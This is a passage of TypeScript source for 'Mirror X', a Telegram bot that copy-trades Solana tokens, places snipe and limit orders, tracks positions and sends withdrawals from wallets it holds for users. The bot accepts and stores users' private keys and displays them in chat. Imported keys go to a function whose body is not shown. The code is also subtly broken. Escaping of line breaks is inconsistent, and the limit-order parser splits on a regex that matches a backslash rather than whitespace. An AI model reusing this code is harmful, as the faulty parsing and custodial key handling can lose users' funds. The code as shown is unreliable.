      const rows = await q("SELECT * FROM mx_trades WHERE uid=$1 AND ($2::text IS NULL OR kind=$2) ORDER BY id DESC LIMIT 8", [id, a ?? null]);
      return await show(c, "📜 <b>TRADE HISTORY</b>\n" + (rows.map(t =>
        `${t.side === "buy" ? "🟢" : "🔴"} ${short(t.mint)} <a href="https://solscan.io/tx/${t.sig}">view</a>`).join("\n") || "No trades yet."),
        new KB().text("⚡ Copy Trades", "history:copy").text("✋ Manual Trades", "history:manual").row()
          .text("📜 All", "history").text("← BACK", "main"));
    }
    if (d === "refs") {
      const n = (await q("SELECT count(*) FROM mx_users WHERE ref=$1", [id]))[0].count;
      const link = `https://t.me/${c.me.username}?start=ref_${id}`;
      return await show(c, `👥 <b>REFERRAL CENTER</b>\nInvited users: ${n}\n<code>${link}</code>`,
        new KB().copyText("📋 Copy Link", link).row().text("← BACK", "main"));
    }
    if (d === "help") return await show(c,
      "❓ <b>HELP</b>\n1. Send SOL to your wallet.\n2. Add a trader and set your amount.\n3. Tap Resume All.\nKeep extra SOL for fees.", back());
  } catch (e: any) { await show(c, "❌ " + esc(e.message), back()); }
});

async function sendKey(c: Context, title: string, kp: Keypair) {
  await c.reply(`<b>${title}</b>\n🔑 Store it securely and never share it. You can export it again from My Wallet.\nPrivate Key:\n<code>${bs58.encode(kp.secretKey)}</code>\n🌸 Your Solana Wallet Address:\n<code>${kp.publicKey.toBase58()}</code>\n🕒 Last updated: ${new Date().toISOString().slice(11, 23)} UTC`,
    { parse_mode: "HTML", protect_content: true, reply_markup: new KB().text("Close", "close") });
}

// ---------- typed input ----------
bot.on("message:text", async (c) => {
  const id = c.from.id, p = pending.get(id);
  const [a, b] = c.message.text.trim().split(/\s+/);
  await c.deleteMessage().catch(() => {});
  let u = await user(id);
  if (!u) return;
  pending.delete(id);
  try {
    if (p?.s === "import") {
      const kp = Keypair.fromSecretKey(bs58.decode(a)), pub = kp.publicKey.toBase58();
      const r = await db.query("UPDATE mx_users SET pub=$1,secret=$2 WHERE id=$3 AND pub IS NULL",
        [pub, enc(kp.secretKey), id]);
      if (!r.rowCount) return;
      await db.query("INSERT INTO mx_wallets(uid,label,pub,secret) VALUES($1,'Main',$2,$3) ON CONFLICT(uid,pub) DO NOTHING",
        [id,pub,enc(kp.secretKey)]);
      await walletAlert(c, pub, kp.secretKey);
      return await walletReady(c, pub, p.msg);
    }
    if (!u.pub) return;
    // a pasted token address opens the trade screen
    if (!p || p.s === "ca") return await tokenScreen(c, new PublicKey(a).toBase58(), u, p?.msg);
    if (p.s === "add") {
      const w = new PublicKey(a).toBase58();
      const n = (await q("SELECT count(*) FROM mx_traders WHERE uid=$1", [id]))[0].count;
      if (w === u.pub || Number(n) >= 5) throw new Error("Own wallet, or 5 traders already");
      await db.query("INSERT INTO mx_traders(uid,wallet) VALUES($1,$2) ON CONFLICT DO NOTHING", [id, w]);
      await show(c, `✅ <b>WALLET TRACKING STARTED</b>\\n<code>${w}</code>\\nPnL tracking starts from now. Existing holdings and earlier trades are excluded from cost-basis calculations.`,
        new KB().text("👥 My Traders", "traders").text("← COPY TRADING", "copy"), p.msg);
      return;
    }
    const limits: any = { amount: [0.001, 10], daily: [0.001, 100], slip: [0.1, 50] };
    if (limits[p.s]) {
      const v = Number(a), [min, max] = limits[p.s];
      if (!(v >= min && v <= max)) throw new Error(`Choose ${min} to ${max}`);
      await db.query(`UPDATE mx_users SET ${p.s}=$1 WHERE id=$2`, [v, id]);
      return await settings(c, await user(id), p.msg);
    }
    if (p.s === "snipe") {
      const amount = Number(a);
      if (!(amount >= 0.001 && amount <= 10)) throw new Error("Enter a SOL amount from 0.001 to 10");
      const [order] = await q("INSERT INTO mx_orders(uid,mint,kind,side,value,status) VALUES($1,$2,'snipe','buy',$3,'open') RETURNING id", [id,p.arg,amount]);
      return await show(c, `🎯 Snipe order #${order.id} is armed. It will buy ${amount} SOL when a live Solana pool appears with at least $10,000 liquidity.\\nNo trade has been placed yet.`, new KB().text("Open Orders","orders").text("← TOKEN","reopen:"+p.arg), p.msg);
    }
    if (p.s === "limit") {
      const parts = c.message.text.trim().split(/\\s+/);
      const side = parts[0]?.toLowerCase();
      const value = Number(parts[1]), target = Number(parts[2]);
      if (!["buy","sell"].includes(side) || !(target > 0)) throw new Error("Use BUY SOL_AMOUNT USD_PRICE or SELL PERCENT USD_PRICE");
      if (side === "buy" && !(value >= 0.001 && value <= 10)) throw new Error("Buy amount must be 0.001–10 SOL");
      if (side === "sell" && !(value >= 1 && value <= 100)) throw new Error("Sell percentage must be 1–100");
      const [order] = await q("INSERT INTO mx_orders(uid,mint,kind,side,value,target_price,status) VALUES($1,$2,'limit',$3,$4,$5,'open') RETURNING id", [id,p.arg,side,side === "sell" ? value/100 : value,target]);
      return await show(c, `⏱ Limit order #${order.id} created.\\n${side.toUpperCase()} trigger: ${target}\\nIt will execute automatically when the market reaches your target.`, new KB().text("Open Orders","orders").text("← TOKEN","reopen:"+p.arg), p.msg);
    }
    if (p.s === "gascustom") {
      const cap = Number(a);
      if (!Number.isSafeInteger(cap) || cap < 1000 || cap > 5_000_000)
        throw new Error("Enter a whole number from 1,000 to 5,000,000 lamports.");
      await db.query("UPDATE mx_users SET gas_level='custom',gas_max_lamports=$1 WHERE id=$2", [cap,id]);
      return await show(c, `⛽ Custom fixed priority fee saved: ${cap.toLocaleString("en-US")} lamports.`,
        new KB().text("⚙️ Gas Settings", `gas:${p.arg}`).row().text("← TOKEN", `reopen:${p.arg}`), p.msg);
    }
    if (p.s === "customsell") {
      const pct = Number(a);
      if (!(pct >= 1 && pct <= 100)) throw new Error("Enter a percentage from 1 to 100");
      return await show(c, await trade(String(id), "sell", p.arg!, pct / 100), back(), p.msg);
    }
    if (p.s === "customtokens") {
      const tokenAmount = Number(a);
      if (!(tokenAmount > 0)) throw new Error("Enter a valid token quantity");
      const pairs: any[] = await fetch(`https://api.dexscreener.com/token-pairs/v1/solana/${p.arg}`).then(r => r.json());
      const pair = (pairs ?? []).filter((x: any) =>
        (x.baseToken?.address === p.arg || x.quoteToken?.address === p.arg) && Number(x.liquidity?.usd ?? 0) > 0
      ).sort((x: any, y: any) => Number(y.liquidity?.usd ?? 0) - Number(x.liquidity?.usd ?? 0))[0];
      const token = pair?.baseToken?.address === p.arg ? pair.baseToken : pair?.quoteToken;
      const tokenPrice = Number(pair?.priceUsd ?? 0);
      if (!tokenPrice) throw new Error("Token price unavailable; try again");
      if (!solPrice) await refreshPrice();
      if (!solPrice) throw new Error("SOL/USD price unavailable; try again");
      const solAmount = tokenAmount * tokenPrice / solPrice;
      if (!(solAmount > 0 && solAmount <= 10)) throw new Error("That token quantity requires an unsupported SOL amount");
      return await show(c, await trade(String(id), "buy", p.arg!, solAmount), back(), p.msg);
    }
    if (p.s === "custom") {
      if (!(Number(a) > 0)) throw new Error("Invalid amount");
      return await show(c, await trade(String(id), "buy", p.arg!, Number(a)), back(), p.msg);
    }
    if (p.s === "send") {
      if (!(Number(b) > 0)) throw new Error("Invalid amount");
      const kp = dec(u.secret);
      const sig = await sendAndConfirmTransaction(conn, new Transaction().add(SystemProgram.transfer({
        fromPubkey: kp.publicKey, toPubkey: new PublicKey(a), lamports: Math.floor(Number(b) * 1e9) })), [kp]);
      admin(`Withdraw: user ${id} ${b} SOL`);
      return await show(c, `✅ Sent: <a href="https://solscan.io/tx/${sig}">view</a>`, back(), p.msg);
    }
  } catch (e: any) {
    const err = p?.s === "import" ? "Invalid key" : esc(e.message);
    await show(c, "❌ " + err, back(u.pub ? "main" : "continue"), p?.msg);
  }
});

// ---------- copy engine ----------
async function copy(sig: string, target: string) {
  const tx = await conn.getParsedTransaction(sig, { maxSupportedTransactionVersion: 0 });
  if (!tx?.meta || tx.meta.err) return;
  const i = tx.transaction.message.accountKeys.findIndex(k => k.pubkey.toBase58() === target);
  if (i < 0) return;
  const solDelta = tx.meta.postBalances[i] - tx.meta.preBalances[i];
  const sum = (list: any[] = []) => {
    const m: Record<string, number> = {};
    for (const x of list)
      if (x.owner === target && !STABLES.includes(x.mint))
        m[x.mint] = (m[x.mint] ?? 0) + Number(x.uiTokenAmount.amount);
    return m;
  };
  const pre = sum(tx.meta.preTokenBalances ?? []), post = sum(tx.meta.postTokenBalances ?? []);
  for (const mint of new Set([...Object.keys(pre), ...Object.keys(post)])) {
    const before = pre[mint] ?? 0, delta = (post[mint] ?? 0) - before;
    const side = delta > 0 && solDelta < 0 ? "buy" : delta < 0 && solDelta > 0 ? "sell" : null;
    if (!side) continue;
    const frac = side === "sell" ? Math.min(1, -delta / before) : 0;
    const followers = await q("SELECT u.*, t.created_at AS tracking_started_at FROM mx_users u JOIN mx_traders t ON t.uid=u.id " +
      "WHERE t.wallet=$1 AND u.pub IS NOT NULL AND u.pub<>$1", [target]);
    for (const f of followers) {
      try {
        const txTime = Number(tx.blockTime ?? 0) * 1000;
        if (!txTime || txTime < new Date(f.tracking_started_at).getTime()) continue;
        // Track positions for every follower, regardless of Auto/Manual copy mode.
        {
          const tokenDecimals = [...(tx.meta!.preTokenBalances ?? []), ...(tx.meta!.postTokenBalances ?? [])]
            .find((b: any) => b.mint === mint && b.owner === target)?.uiTokenAmount?.decimals ?? 0;
          const tokenAmount = Math.abs(delta) / Math.pow(10, tokenDecimals);
          const feeSol = tx.transaction.message.accountKeys[0]?.pubkey?.toBase58?.() === target
            ? Number(tx.meta!.fee ?? 0) / 1e9 : 0;
          const solAmount = Math.max(0, Math.abs(solDelta) / 1e9 - (side === "buy" ? feeSol : 0));
          const pairs: any[] = await fetch(`https://api.dexscreener.com/token-pairs/v1/solana/${mint}`)
            .then(async r => r.ok ? r.json() : []);
          const pair = (pairs ?? []).filter((p: any) => p?.baseToken?.address === mint || p?.quoteToken?.address === mint)
            .sort((a: any, b: any) => Number(b?.liquidity?.usd ?? 0) - Number(a?.liquidity?.usd ?? 0))[0];
          const tokenInfo = pair?.baseToken?.address === mint ? pair.baseToken
            : pair?.quoteToken?.address === mint ? pair.quoteToken : null;
          const tokenName = String(tokenInfo?.name ?? "Unknown token");
          const tokenSymbol = String(tokenInfo?.symbol ?? "TOKEN");
          if (!solPrice) await refreshPrice();
          const priceSol = solPrice > 0 ? Number(pair?.priceUsd ?? 0) / solPrice : 0;
          const [position] = await q(
            `INSERT INTO mx_tracker_positions(uid,wallet,mint,token_name,token_symbol,qty,cost_sol,realized_sol,last_price_sol)
             VALUES($1,$2,$3,$4,$5,0,0,0,$6)
             ON CONFLICT(uid,wallet,mint) DO UPDATE SET token_name=EXCLUDED.token_name,
             token_symbol=EXCLUDED.token_symbol,last_price_sol=EXCLUDED.last_price_sol,updated_at=now()
             RETURNING qty,cost_sol,realized_sol,message_id`,
            [f.id,target,mint,tokenName,tokenSymbol,priceSol]);
          let qty = Number(position.qty), cost = Number(position.cost_sol), realized = Number(position.realized_sol);
          if (side === "buy") { qty += tokenAmount; cost += solAmount; }
          else {
            const matched = Math.min(qty, tokenAmount);
            const removedCost = qty > 0 ? cost * matched / qty : 0;
            realized += tokenAmount > 0 ? solAmount * matched / tokenAmount - removedCost : 0;
            qty -= matched; cost -= removedCost;
          }
          await db.query(`UPDATE mx_tracker_positions SET qty=$4,cost_sol=$5,realized_sol=$6,last_price_sol=$7,last_sig=$8,last_action=$9,updated_at=now()
            WHERE uid=$1 AND wallet=$2 AND mint=$3`, [f.id,target,mint,qty,cost,realized,priceSol,sig,side]);
          const valueSol = qty * priceSol, unrealized = valueSol - cost, total = realized + unrealized;
          const fmt = (n: number) => n.toLocaleString("en-US", { maximumFractionDigits: 6 });
          const pct = cost > 0 ? unrealized / cost * 100 : 0;
          const action = side === "buy" ? "🟢 BUY" : "🔴 SELL";
          const cardText = `<b>📊 MIRROR X · LIVE POSITION</b>\\n<b>${esc(tokenName)} (${esc(tokenSymbol)})</b> · ${action}\\nTrader: <code>${target}</code>\\n\\n<b>Current position</b>\\nTokens: <b>${fmt(qty)}</b>\\nPosition value: <b>${fmt(valueSol)} SOL</b>\\nCost basis: <b>${fmt(cost)} SOL</b>\\nUnrealized PnL: <b>${unrealized >= 0 ? "+" : ""}${fmt(unrealized)} SOL (${pct.toFixed(2)}%)</b>\\nRealized PnL: <b>${realized >= 0 ? "+" : ""}${fmt(realized)} SOL</b>\\nTotal tracked PnL: <b>${total >= 0 ? "+" : ""}${fmt(total)} SOL</b>\\n\\n<a href="https://solscan.io/tx/${sig}">View transaction</a>`;
          const cardOpts = { parse_mode: "HTML" as const, link_preview_options: { is_disabled: true } };
          if (position.message_id) {
            await bot.api.editMessageText(f.id, Number(position.message_id), cardText, cardOpts)
              .catch(async () => {
                const sent = await bot.api.sendMessage(f.id, cardText, cardOpts);
                await db.query("UPDATE mx_tracker_positions SET message_id=$4 WHERE uid=$1 AND wallet=$2 AND mint=$3", [f.id,target,mint,sent.message_id]);
              });
          } else {
            const sent = await bot.api.sendMessage(f.id, cardText, cardOpts);
            await db.query("UPDATE mx_tracker_positions SET message_id=$4 WHERE uid=$1 AND wallet=$2 AND mint=$3", [f.id,target,mint,sent.message_id]);
          }
        }
        if (!f.copy) continue;
        if (side === "sell" && (await held(f.pub, mint)) === 0n) continue;
        if (f.mode === "manual") {
          const [s] = await q("INSERT INTO mx_signals(uid,side,mint,frac) VALUES($1,$2,$3,$4) RETURNING id",
            [f.id, side, mint, frac]);
          await bot.api.sendMessage(f.id,
            `🔔 <b>NEW TRADE SIGNAL</b>\nToken: <code>${mint}</code>\nNetwork: Solana\nTrader: ${short(target)}\nAction: ${side.toUpperCase()}`,
            opts(new KB().text("✅ APPROVE", `ok:${s.id}`).text("❌ REJECT", `no:${s.id}`).row()
              .url("📊 Trade Details", `https://solscan.io/tx/${sig}`)));
          continue;
        }
        if (side === "buy") {
          const [r] = await q("SELECT COALESCE(SUM(sol),0) AS s FROM mx_trades WHERE uid=$1 AND kind='copy' AND at > now() - interval '24 hours'", [f.id]);
          if (Number(r.s) + Number(f.amount) > Number(f.daily)) continue;
        }
        const text = await trade(f.id, side, mint, side === "buy" ? Number(f.amount) : frac, "copy");
        await bot.api.sendMessage(f.id, "🪞 Copied trade\n" + text, opts(back()));
      } catch (e: any) {
        await bot.api.sendMessage(f.id, `Copy ${side} skipped: ${e.message}`).catch(() => {});
      }
    }
  }
}

async function trackerPriceLoop() {
  for (;;) {
    await new Promise(r => setTimeout(r, 60_000));
    try {
      if (!solPrice) await refreshPrice();
      if (!solPrice) continue;
      const positions = await q("SELECT * FROM mx_tracker_positions WHERE qty > 0 AND message_id IS NOT NULL");
      for (const p of positions) {
        try {
          const response = await fetch(`https://api.dexscreener.com/token-pairs/v1/solana/${p.mint}`);
          if (!response.ok) continue;
          const pairs: any[] = await response.json();
          const pair = (pairs ?? []).filter((x: any) =>
            (x?.baseToken?.address === p.mint || x?.quoteToken?.address === p.mint) &&
            Number(x?.priceUsd ?? 0) > 0
          ).sort((a: any,b: any) => Number(b?.liquidity?.usd ?? 0)-Number(a?.liquidity?.usd ?? 0))[0];
          if (!pair) continue;
          const priceSol = Number(pair.priceUsd) / solPrice;
          await db.query("UPDATE mx_tracker_positions SET last_price_sol=$4,updated_at=now() WHERE uid=$1 AND wallet=$2 AND mint=$3",
            [p.uid,p.wallet,p.mint,priceSol]);
          const qty=Number(p.qty), cost=Number(p.cost_sol), realized=Number(p.realized_sol);
          const value=qty*priceSol, unrealized=value-cost, total=realized+unrealized;
          const fmt=(n:number)=>n.toLocaleString("en-US",{maximumFractionDigits:6});
          const pct=cost>0?unrealized/cost*100:0;
          const action=p.last_action==="sell"?"🔴 SELL":"🟢 BUY";
          const cardText=`<b>📊 MIRROR X · LIVE POSITION</b>\\n<b>${esc(p.token_name ?? "Unknown token")} (${esc(p.token_symbol ?? "TOKEN")})</b> · ${action}\\nTrader: <code>${p.wallet}</code>\\n\\n<b>Current position</b>\\nTokens: <b>${fmt(qty)}</b>\\nPosition value: <b>${fmt(value)} SOL</b>\\nCost basis: <b>${fmt(cost)} SOL</b>\\nUnrealized PnL: <b>${unrealized>=0?"+":""}${fmt(unrealized)} SOL (${pct.toFixed(2)}%)</b>\\nRealized PnL: <b>${realized>=0?"+":""}${fmt(realized)} SOL</b>\\nTotal tracked PnL: <b>${total>=0?"+":""}${fmt(total)} SOL</b>\\n\\n<a href="https://solscan.io/tx/${p.last_sig}">View latest transaction</a>\\n<i>Price refreshed ${new Date().toISOString().slice(11,19)} UTC</i>`;
          await bot.api.editMessageText(p.uid,Number(p.message_id),cardText,
            {parse_mode:"HTML",link_preview_options:{is_disabled:true}});
        } catch(e:any) { console.error("Tracker price refresh:",p.mint,e.message); }
      }
    } catch(e) { console.error("Tracker price loop:",e); }
  }
}

async function watch() {
  const seen = new Map<string, string | undefined>();
  for (;;) {
    await new Promise(r => setTimeout(r, 4000));
    try {
      const rows = await q("SELECT DISTINCT wallet FROM mx_traders");
      const active = new Set<string>(rows.map(r => r.wallet));
      for (const t of seen.keys()) if (!active.has(t)) seen.delete(t);
      for (const t of active) {
        try {
          const first = !seen.has(t);
          const sigs = await conn.getSignaturesForAddress(new PublicKey(t),
            first ? { limit: 1 } : { until: seen.get(t), limit: 20 });
          if (first) { seen.set(t, sigs[0]?.signature); continue; }
          for (const s of sigs.reverse()) {
            seen.set(t, s.signature);
            if (!s.err) await copy(s.signature, t);
          }
        } catch (e: any) { console.error(`Watch ${t}:`, e.message); }
      }
    } catch (e) { console.error(e); }
  }
}

// ---------- conditional order engine ----------
async function processOrders() {
  const rows = await q("SELECT * FROM mx_orders WHERE status='open' ORDER BY created_at ASC LIMIT 30");
  for (const o of rows) {
    try {
      const u = await user(o.uid);
      if (!u?.pub || !u?.secret) {
        await db.query("UPDATE mx_orders SET status='failed',error=$2 WHERE id=$1", [o.id,"Wallet unavailable"]);
        continue;
      }
      const response = await fetch(`https://api.dexscreener.com/token-pairs/v1/solana/${o.mint}`);
      if (!response.ok) continue;
      const pairs: any[] = await response.json();
      const pair = (pairs ?? []).filter((p: any) =>
        (p.baseToken?.address === o.mint || p.quoteToken?.address === o.mint) &&
        Number(p.liquidity?.usd ?? 0) > 0
      ).sort((a: any,b: any) => Number(b.liquidity?.usd ?? 0)-Number(a.liquidity?.usd ?? 0))[0];
      if (!pair) continue;
      const price = Number(pair.priceUsd ?? 0);
      const liquidity = Number(pair.liquidity?.usd ?? 0);
      const ready = o.kind === "snipe"
        ? liquidity >= 10_000
        : price > 0 && (o.side === "buy" ? price <= Number(o.target_price) : price >= Number(o.target_price));
      if (!ready) continue;
      const claimed = await db.query("UPDATE mx_orders SET status='executing' WHERE id=$1 AND status='open'", [o.id]);
      if (!claimed.rowCount) continue;
      try {
        const result = await trade(String(o.uid), o.side, o.mint, Number(o.value), o.kind);
        await db.query("UPDATE mx_orders SET status='executed',executed_at=now() WHERE id=$1", [o.id]);
        await bot.api.sendMessage(o.uid, `🤖 <b>${o.kind.toUpperCase()} EXECUTED</b>\\n${result}`, opts(back()));
      } catch (e: any) {
        await db.query("UPDATE mx_orders SET status='failed',error=$2 WHERE id=$1", [o.id,String(e.message).slice(0,500)]);
        await bot.api.sendMessage(o.uid, `❌ ${o.kind.toUpperCase()} order #${o.id} failed: ${esc(e.message)}`).catch(() => {});
      }
    } catch (e: any) {
      console.error("Order worker:", o.id, e.message);
    }
  }
}
async function orderLoop() {
  for (;;) {
    try { await processOrders(); } catch (e) { console.error("Order loop:", e); }
    await new Promise(r => setTimeout(r, 5000));
  }
}

// ---------- boot ----------
await db.query(`
  CREATE TABLE IF NOT EXISTS mx_users(id BIGINT PRIMARY KEY, pub TEXT, secret TEXT,
    ref BIGINT, copy BOOLEAN DEFAULT false, amount NUMERIC DEFAULT 0.01);
  ALTER TABLE mx_users ADD COLUMN IF NOT EXISTS mode TEXT DEFAULT 'auto';
  ALTER TABLE mx_users ADD COLUMN IF NOT EXISTS daily NUMERIC DEFAULT 0.5;
  ALTER TABLE mx_users ADD COLUMN IF NOT EXISTS slip NUMERIC;
  ALTER TABLE mx_users ADD COLUMN IF NOT EXISTS trade_mode TEXT DEFAULT 'buy';
  ALTER TABLE mx_users ADD COLUMN IF NOT EXISTS gas_level TEXT DEFAULT 'auto';
  ALTER TABLE mx_users ADD COLUMN IF NOT EXISTS gas_max_lamports BIGINT DEFAULT 100000;
  CREATE TABLE IF NOT EXISTS mx_traders(uid BIGINT, wallet TEXT, PRIMARY KEY(uid,wallet));
  ALTER TABLE mx_traders ADD COLUMN IF NOT EXISTS created_at TIMESTAMPTZ DEFAULT now();
  CREATE TABLE IF NOT EXISTS mx_tracker_positions(
    uid BIGINT NOT NULL, wallet TEXT NOT NULL, mint TEXT NOT NULL,
    token_name TEXT, token_symbol TEXT, qty NUMERIC NOT NULL DEFAULT 0,
    cost_sol NUMERIC NOT NULL DEFAULT 0, realized_sol NUMERIC NOT NULL DEFAULT 0,
    last_price_sol NUMERIC NOT NULL DEFAULT 0, message_id BIGINT, last_sig TEXT, last_action TEXT, updated_at TIMESTAMPTZ DEFAULT now(),
    
    PRIMARY KEY(uid,wallet,mint)
  );
  ALTER TABLE mx_tracker_positions ADD COLUMN IF NOT EXISTS message_id BIGINT;
  ALTER TABLE mx_tracker_positions ADD COLUMN IF NOT EXISTS last_sig TEXT;
  ALTER TABLE mx_tracker_positions ADD COLUMN IF NOT EXISTS last_action TEXT;
  CREATE TABLE IF NOT EXISTS mx_signals(id SERIAL PRIMARY KEY, uid BIGINT, side TEXT,
    mint TEXT, frac NUMERIC, at TIMESTAMPTZ DEFAULT now());
  CREATE TABLE IF NOT EXISTS mx_trades(id SERIAL PRIMARY KEY, uid BIGINT,
    side TEXT, mint TEXT, sig TEXT, at TIMESTAMPTZ DEFAULT now());
  ALTER TABLE mx_trades ADD COLUMN IF NOT EXISTS sol NUMERIC DEFAULT 0;
  ALTER TABLE mx_trades ADD COLUMN IF NOT EXISTS kind TEXT DEFAULT 'manual';
  ALTER TABLE mx_trades ADD COLUMN IF NOT EXISTS priority_fee_lamports BIGINT;
  CREATE TABLE IF NOT EXISTS mx_snapshots(uid BIGINT, day DATE, usd NUMERIC, PRIMARY KEY(uid, day));
  CREATE TABLE IF NOT EXISTS mx_watchlist(uid BIGINT, mint TEXT, created_at TIMESTAMPTZ DEFAULT now(), PRIMARY KEY(uid,mint));
  ALTER TABLE mx_users ADD COLUMN IF NOT EXISTS multi_enabled BOOLEAN DEFAULT false;
  CREATE TABLE IF NOT EXISTS mx_wallets(
    id BIGSERIAL PRIMARY KEY, uid BIGINT NOT NULL, label TEXT NOT NULL,
    pub TEXT NOT NULL, secret TEXT NOT NULL, created_at TIMESTAMPTZ DEFAULT now(),
    UNIQUE(uid,pub)
  );
  INSERT INTO mx_wallets(uid,label,pub,secret)
    SELECT id,'Main',pub,secret FROM mx_users WHERE pub IS NOT NULL AND secret IS NOT NULL
    ON CONFLICT(uid,pub) DO NOTHING;
  CREATE TABLE IF NOT EXISTS mx_orders(id BIGSERIAL PRIMARY KEY, uid BIGINT NOT NULL, mint TEXT NOT NULL,
    kind TEXT NOT NULL CHECK(kind IN ('snipe','limit')), side TEXT NOT NULL CHECK(side IN ('buy','sell')),
    value NUMERIC NOT NULL, target_price NUMERIC, status TEXT NOT NULL DEFAULT 'open',
    created_at TIMESTAMPTZ DEFAULT now(), executed_at TIMESTAMPTZ, error TEXT);
  CREATE INDEX IF NOT EXISTS mx_orders_open_idx ON mx_orders(status,created_at);
  UPDATE mx_orders SET status='failed', error='Worker restarted during execution; verify transaction history before recreating this order' WHERE status='executing';`);
await bot.api.setMyName("Mirror X").catch(() => {});
await bot.api.setMyDescription("WELCOME TO MIRROR X\nSolana trading and copy trading\nYour wallet, your limits\nTap Start to begin")
  .catch(() => {});
bot.catch((e) => console.error(e.error));
watch().catch(console.error);
trackerPriceLoop().catch(console.error);
orderLoop().catch(console.error);
refreshPrice();
setInterval(refreshPrice, 60_000);
bot.start();
